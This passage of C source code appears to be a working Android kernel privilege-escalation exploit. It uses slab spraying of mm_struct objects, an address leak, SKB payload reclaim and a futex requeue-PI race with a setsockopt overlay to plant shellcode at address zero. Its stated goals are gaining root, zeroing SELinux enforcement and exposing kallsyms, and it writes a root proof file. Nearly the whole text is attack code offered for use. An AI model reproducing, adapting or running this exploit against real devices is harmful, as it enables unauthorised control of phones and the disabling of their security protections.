                      46 /* MCAST_JOIN_SOURCE_GROUP */,
                      greqs, (unsigned int)sizeof(greqs));
    overlay_errno = errno;
    overlay_ret = (int32_t)or;
    overlay_done = 1;
    while (!stop_spin)
        syscall(__NR_setsockopt, tcp_fd, IPPROTO_IP,
                46, greqs, (unsigned int)sizeof(greqs));
    for (;;) sleep(1);
    return NULL;
}

static void *owner_thread(void *arg) {
    (void)arg;
    pin_cpu(cpu_owner);
    owner_tid = (int32_t)syscall(__NR_gettid);
    futex6(&f_pi_target, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
    while (!waiter_ready) { }
    owner_started = 1;
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_nsec += 400000000L;
    if (ts.tv_nsec >= 1000000000L) { ts.tv_nsec -= 1000000000L; ts.tv_sec++; }
    long rr = futex6(&f_pi_chain, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, &ts, NULL, 0);
    int e = errno;
    owner_futex_ret = (int32_t)rr;
    owner_futex_errno = e;
    owner_done = 1;
    gl_log("[O] chain futex ret=%ld errno=%d\n", rr, e);
    while (!stop_spin) { __asm__ volatile("" ::: "memory"); }
    for (;;) sleep(1);
    return NULL;
}

static void build_greqs(u32 base) {
    memset(greqs, 0, sizeof(greqs));
    *(uint16_t *)(greqs + 4) = AF_INET;
    *(uint16_t *)(greqs + 132) = AF_INET;
    *(uint32_t *)(greqs + 8) = 0;
    u32 d = 0x3c;
    memset(greqs + d, 0, 0x24);
    *(uint32_t *)(greqs + d + 0x00) = g_probe_tree ? 0xdead0000u : 2; /* W->tree.pc */
    *(uint32_t *)(greqs + d + 0x04) = 0;       /* W->tree.right */
    *(uint32_t *)(greqs + d + 0x08) = 0;       /* W->tree.left */
    *(uint32_t *)(greqs + d + 0x0c) = 0;       /* W->pi_tree.pc */
    *(uint32_t *)(greqs + d + 0x10) = 0;
    *(uint32_t *)(greqs + d + 0x14) = 0;
    *(uint32_t *)(greqs + d + 0x18) = 0;       /* W->task */
    *(uint32_t *)(greqs + d + 0x1c) = g_probe_lock ? 0xdead0000u : base; /* W->lock */
    *(uint32_t *)(greqs + d + 0x20) = g_prio;  /* W->prio */
    *(uint16_t *)(greqs + 4) = AF_INET;
    *(uint16_t *)(greqs + 132) = AF_INET;
    *(uint32_t *)(greqs + 8) = 0;
}

static void log_tstat(const char *tag) {
    for (int k = 0; k < 2; k++) {
        int tid = k ? owner_tid : waiter_tid;
        char p[64];
        snprintf(p, sizeof(p), "/proc/self/task/%d/stat", tid);
        int fd = open(p, O_RDONLY);
        if (fd < 0) { gl_log("[P] %s tid=%d open err=%d\n", tag, tid, errno); continue; }
        char buf[512];
        int n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (n <= 0) continue;
        buf[n] = 0;
        char *rp = strrchr(buf, ')');
        if (!rp) continue;
        char *tok[24];
        int nt = 0;
        char *sv = NULL;
        for (char *t = strtok_r(rp + 2, " ", &sv); t && nt < 24; t = strtok_r(NULL, " ", &sv))
            tok[nt++] = t;
        if (nt > 16)
            gl_log("[P] %s tid=%d priority=%s nice=%s\n", tag, tid, tok[15], tok[16]);
    }
}

static void run_trigger(u32 base) {
    build_greqs(base);
    errno = 0;
    tcp_fd = (int)syscall(__NR_socket, AF_INET, SOCK_STREAM, 0);
    if (tcp_fd < 0) {
        struct rlimit rl2;
        getrlimit(RLIMIT_NOFILE, &rl2);
        gl_log("[M] trigger: base=%08x tcp_fd=%d errno=%d nofile=%ld/%ld\n",
               base, tcp_fd, errno, (long)rl2.rlim_cur, (long)rl2.rlim_max);
        return;
    }
    gl_log("[M] trigger: base=%08x tcp_fd=%d\n", base, tcp_fd);
    pthread_t thw, tho;
    pthread_create(&thw, NULL, waiter_thread, NULL);
    pthread_create(&tho, NULL, owner_thread, NULL);
    while (!waiter_waiting) { }
    while (!owner_started) { }
    while (!(f_pi_chain & 0x80000000u)) { }
    {
        int spins = 0;
        for (;;) {
            errno = 0;
            long pr = futex6(&f_wait, FUTEX_WAKE | FUTEX_PRIVATE_FLAG, 1, NULL, NULL, 0);
            if (pr < 0 && errno == EINVAL) break;
            if (++spins > 2000000) { gl_log("[M] probe timeout\n"); return; }
        }
    }
    errno = 0;
    requeue_ret = (int32_t)futex6(&f_wait, FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE_FLAG,
                                  1, (void *)1, &f_pi_target, 0);
    requeue_errno = errno;
    gl_log("[M] CMP_REQUEUE_PI ret=%d errno=%d\n", requeue_ret, requeue_errno);
    log_tstat("afterCMP");
    if (requeue_errno != 35) { gl_log("[M] no EDEADLK\n"); return; }
    while (!overlay_done) { }
    gl_log("[M] overlay done ret=%d errno=%d; waiting owner timeout...\n",
           overlay_ret, overlay_errno);
    log_tstat("afterOVL");
    for (int i = 0; i < 4000 && !owner_done; i++) usleep(1000);
    gl_log("[M] tick done owner_done=%d ret=%d errno=%d\n", owner_done,
           owner_futex_ret, owner_futex_errno);
}

/* ARM code planted at user page 0; called from kernel via blx 0 with r0=cred */
static void root_setup_page0(int rootmode) {
    if (!rootmode) return;
    errno = 0;
    void *p0 = mmap((void *)0, 4096, PROT_READ | PROT_WRITE | PROT_EXEC,
                    MAP_FIXED | MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    gl_log("[R] mmap0=%p errno=%d\n", p0, errno);
    if (p0 == (void *)0) {
        memcpy(p0, g_sc_restore, sizeof(g_sc_restore));
        gl_log("[R] shellcode planted at 0\n");
    }
}

#ifndef __NR_syslog
#define __NR_syslog 103
#endif
#ifndef __NR_sethostname
#define __NR_sethostname 74
#endif

static void root_try(void) {
    errno = 0;
    long sr = syscall(__NR_sethostname, "pwn", 3);
    int srv = errno;
    int u = getuid();
    int e = geteuid();
    gl_log("[R] sethostname ret=%ld errno=%d uid=%d euid=%d\n", sr, srv, u, e);
    if (u == 0 || e == 0) {
        gl_log("[R] ROOT!\n");
        int f = open("/data/data/com.termux/files/home/root_proof.txt",
                     O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (f >= 0) {
            const char *m = "ROOT uid=0 euid=0\n";
            write(f, m, 18);
            close(f);
            gl_log("[R] proof written\n");
        }
    }
}

/* ------------------------------------------------------------------ */
int main(int argc, char **argv) {
    setbuf(stdout, NULL);
    {
        const char *ow_home = getenv("LSPRIVILEGE_HOME");
        if (ow_home && *ow_home) {
            char ow_logp[512];
            snprintf(ow_logp, sizeof(ow_logp), "%s/gl32.log", ow_home);
            g_log_open(ow_logp);
        } else {
            g_log_open("/data/data/com.termux/files/home/gl32.log");
        }
    }
    struct rlimit rl = { 4096, 4096 };
    setrlimit(RLIMIT_NOFILE, &rl);
    int rootmode = (argc > 1 && strcmp(argv[1], "root") == 0);
    int dry = (argc > 1 && strcmp(argv[1], "dry") == 0);
    int leakonly = (argc > 1 && strcmp(argv[1], "leak") == 0);
    g_probe_tree = (argc > 1 && strcmp(argv[1], "probeT") == 0);
    g_probe_owner = (argc > 1 && strcmp(argv[1], "probeO") == 0);
    g_probe_lock = (argc > 1 && strcmp(argv[1], "probeL") == 0);
    g_alt = (argc > 1 && strcmp(argv[1], "alt") == 0);
    g_spin = (argc > 1 && strcmp(argv[1], "spin") == 0) ? 1 :
             (argc > 1 && strcmp(argv[1], "spin0") == 0) ? 2 : 0;
    g_idle = (argc > 1 && strcmp(argv[1], "idle") == 0);
    g_krw = (argc > 1 && strcmp(argv[1], "krw") == 0);
    if (argc > 1 && strcmp(argv[1], "z") == 0) {
        g_z = 1;
        if (argc > 2) g_zarg = (u32)strtoul(argv[2], NULL, 16);
    }
    if (argc > 1 && strcmp(argv[1], "ff") == 0) {
        g_ff = 1;
        if (argc > 2) g_ff_target = (u32)strtoul(argv[2], NULL, 16);
    }
    g_cap = (argc > 1 && (strcmp(argv[1], "cap") == 0 || strcmp(argv[1], "cap2") == 0 ||
                          strcmp(argv[1], "cap3") == 0 || strcmp(argv[1], "idle") == 0 ||
                          strcmp(argv[1], "spin") == 0 || strcmp(argv[1], "spin0") == 0));
    g_sc_sel = (argc > 1 && strcmp(argv[1], "cap2") == 0) ? 1 :
               (argc > 1 && strcmp(argv[1], "cap3") == 0) ? 2 : 0;
    int spray_slabs = SPRAY_SLABS;
    if (argc > 2) spray_slabs = atoi(argv[2]);
    if (spray_slabs < 2) spray_slabs = 2;
    if (spray_slabs > 40) spray_slabs = 40;
    if (g_krw && argc > 3) g_magisk_src = argv[3];

    pin_cpu(2);
    root_setup_page0(rootmode);
    gl_log("[*] gl32 start pid=%d dry=%d leakonly=%d spray_slabs=%d probeT=%d probeO=%d probeL=%d\n",
           getpid(), dry, leakonly, spray_slabs, g_probe_tree, g_probe_owner, g_probe_lock);

    struct ks_shared *st = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED) { gl_log("[!] mmap st failed\n"); return 1; }
    memset(st, 0, 4096);

    /* ---- 1. spray slabs (pinned mm_struct children) ---- */
    int spray_n = spray_slabs * MM_OBJS;
    pid_t *spray_pids = calloc((size_t)spray_n, sizeof(pid_t));
    int *spray_fds = calloc((size_t)spray_n, sizeof(int));
    gl_log("[*] spray %d children...\n", spray_n);
    int made = 0;
    for (int i = 0; i < spray_n; i++) {
        pid_t p = fork_pause();
        if (p <= 0) break;
        spray_pids[i] = p;
        spray_fds[i] = pin_mm(p);
        if (spray_fds[i] < 0) { gl_log("[!] pin_mm spray %d failed errno=%d\n", i, errno); break; }
        made++;
    }
    gl_log("[*] spray made=%d\n", made);
    spray_n = made;

    /* kill spray children; their mm stay pinned by fds */
    for (int i = 0; i < spray_n; i++) kill_wait(spray_pids[i]);
    gl_log("[*] spray children killed\n");
    usleep(50000);

    /* ---- 2. target group: pre / leak / post ---- */
    pid_t pre_pids[PRE_N]; int pre_fds[PRE_N];
    pid_t post_pids[POST_N]; int post_fds[POST_N];
    gl_log("[*] pre %d children...\n", PRE_N);
    for (int i = 0; i < PRE_N; i++) {
        pre_pids[i] = fork_pause();
        pre_fds[i] = pin_mm(pre_pids[i]);
    }
    gl_log("[*] pre done\n");

    int go[2];
    pipe(go);
    pid_t leak_pid = fork();
    if (leak_pid == 0) {
        close(go[1]);
        char c;
        while (read(go[0], &c, 1) < 0 && errno == EINTR) {}
        close(go[0]);
        ks_find_collisions(st);
        _exit(0);
    }
    close(go[0]);
    int leak_fd = pin_mm(leak_pid);
    gl_log("[*] leak child=%d fd=%d\n", leak_pid, leak_fd);

    gl_log("[*] post %d children...\n", POST_N);
    for (int i = 0; i < POST_N; i++) {
        post_pids[i] = fork_pause();
        post_fds[i] = pin_mm(post_pids[i]);
    }
    gl_log("[*] post done\n");

    char go_c = 'x';
    if (write(go[1], &go_c, 1) != 1) gl_log("[!] go write failed\n");
    close(go[1]);

    for (int i = 0; i < PRE_N; i++) kill_wait(pre_pids[i]);
    for (int i = 0; i < POST_N; i++) kill_wait(post_pids[i]);

    /* wait for the leak child to finish collisions */
    while (!st->done) usleep(2000);
    int wst = 0;
    waitpid(leak_pid, &wst, 0);
    gl_log("[*] leak child done nf=%d status=%d\n", st->nf, wst);
    if (st->nf < 2) { gl_log("[!] collisions failed\n"); return 1; }

    u32 mm = 0;
    if (!ks_brute_mm(st, &mm)) { gl_log("[!] brute mm failed\n"); return 1; }
    u32 base = mm & ~(MM_SLAB - 1);
    u32 idx = (mm - base) / MM_STRIDE;
    gl_log("[+] mm=%08x base=%08x idx=%u\n", mm, base, idx);
    if (idx >= MM_OBJS) { gl_log("[!] idx out of range\n"); return 1; }
    if (leakonly) return 0;

    /* ---- 3. reclaim: free the target slab, send payload SKBs ---- */
    u8 *payload = NULL;
    if (posix_memalign((void **)&payload, 4096, SKB_SIZE) != 0 || !payload) {
        gl_log("[!] payload alloc failed\n"); return 1;
    }
    make_fake_page(payload, base, g_z ? g_zarg : TARGET_SELINUX);

    static int sv[SKB_PAIRS][2];
    for (int p = 0; p < SKB_PAIRS; p++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv[p]) < 0) { gl_log("[!] socketpair\n"); return 1; }
        int snd = 1 << 20;
        setsockopt(sv[p][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        int fl = fcntl(sv[p][0], F_GETFL, 0);
        fcntl(sv[p][0], F_SETFL, fl | O_NONBLOCK);
    }
    gl_log("[*] sockets ready\n");

    /* close target-slab objects (except leak_fd) */
    u32 pre_start = (idx > 0) ? (u32)(PRE_N - idx) : (u32)PRE_N;
    u32 post_end = (u32)(MM_OBJS - 1 - idx);
    if (idx > 0) { close(pre_fds[PRE_N - 1]); pre_fds[PRE_N - 1] = -1; }
    else { close(post_fds[0]); post_fds[0] = -1; }
    for (u32 i = pre_start; i < (u32)PRE_N; i++) if (pre_fds[i] >= 0) { close(pre_fds[i]); pre_fds[i] = -1; }
    for (u32 i = 0; i < post_end; i++) if (post_fds[i] >= 0) { close(post_fds[i]); post_fds[i] = -1; }
    gl_log("[*] target slab fds closed (pre_start=%u post_end=%u)\n", pre_start, post_end);

    /* drain trigger: free one object in SPRAY_SLABS-1 spray slabs */
    for (int i = 0; i < spray_slabs - 1; i++) {
        int k = i * MM_OBJS;
        if (k < spray_n && spray_fds[k] >= 0) { close(spray_fds[k]); spray_fds[k] = -1; }
    }
    sched_yield(); sched_yield();

    close(leak_fd);
    leak_fd = -1;
    gl_log("[*] leak_fd closed -> slab freed; sending SKBs\n");

    int sent = 0;
    for (int round = 0; round < 40; round++) {
        int progressed = 0;
        for (int p = 0; p < SKB_PAIRS; p++) {
            ssize_t n = send(sv[p][0], payload, SKB_SIZE, MSG_DONTWAIT);
            if (n == SKB_SIZE) { sent++; progressed = 1; }
        }
        if (!progressed) break;
    }
    gl_log("[*] payload SKBs sent=%d\n", sent);
    if (dry) { gl_log("[*] dry stop\n"); return 0; }

    /* ---- 4. trigger the chain ---- */
    run_trigger(base);
    stop_spin = 1;
    if (g_ff) {
        int kf = open("/proc/sys/kernel/kptr_restrict", O_RDONLY);
        if (kf >= 0) {
            char kb[32];
            int kn = read(kf, kb, sizeof(kb) - 1);
            if (kn > 0) { kb[kn] = 0; gl_log("[F] kptr_restrict=%s\n", kb); }
            close(kf);
        } else {
            gl_log("[F] kptr open errno=%d\n", errno);
        }
    }
    if (g_krw) {
        if (do_krw(base)) {
            gl_log("[M] payload kept alive; sleeping\n");
            for (;;) sleep(1);
        }
        return 0;
    }
    if (g_idle) {
        for (int i = 0; i < 30; i++) {
            sleep(2);
            gl_log("[S] alive +%ds\n", (i + 1) * 2);
        }
        for (;;) sleep(1);
    }
    if (g_spin) {
        if (g_spin == 1)
            syscall(__NR_sethostname, "pwn", 3);
        volatile unsigned long x = 0;
        for (;;) x++;
    }
    root_try();

    /* ---- 5. check whether selinux_enforcing got zeroed ---- */
    usleep(200000);
    {
        int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
        if (fd >= 0) {
            char b[16] = {0};
            int n = read(fd, b, sizeof(b) - 1);
            gl_log("[+] selinux/enforce open OK n=%d val=%s\n", n, b);
            close(fd);
        } else {
            gl_log("[-] selinux/enforce open failed errno=%d\n", errno);
        }
        fd = open("/proc/kallsyms", O_RDONLY);
        if (fd >= 0) { gl_log("[+] /proc/kallsyms NOW READABLE\n"); close(fd); }
        else gl_log("[-] kallsyms still denied errno=%d\n", errno);
    }
    gl_log("[*] done\n");
    for (;;) sleep(1);
    return 0;
}
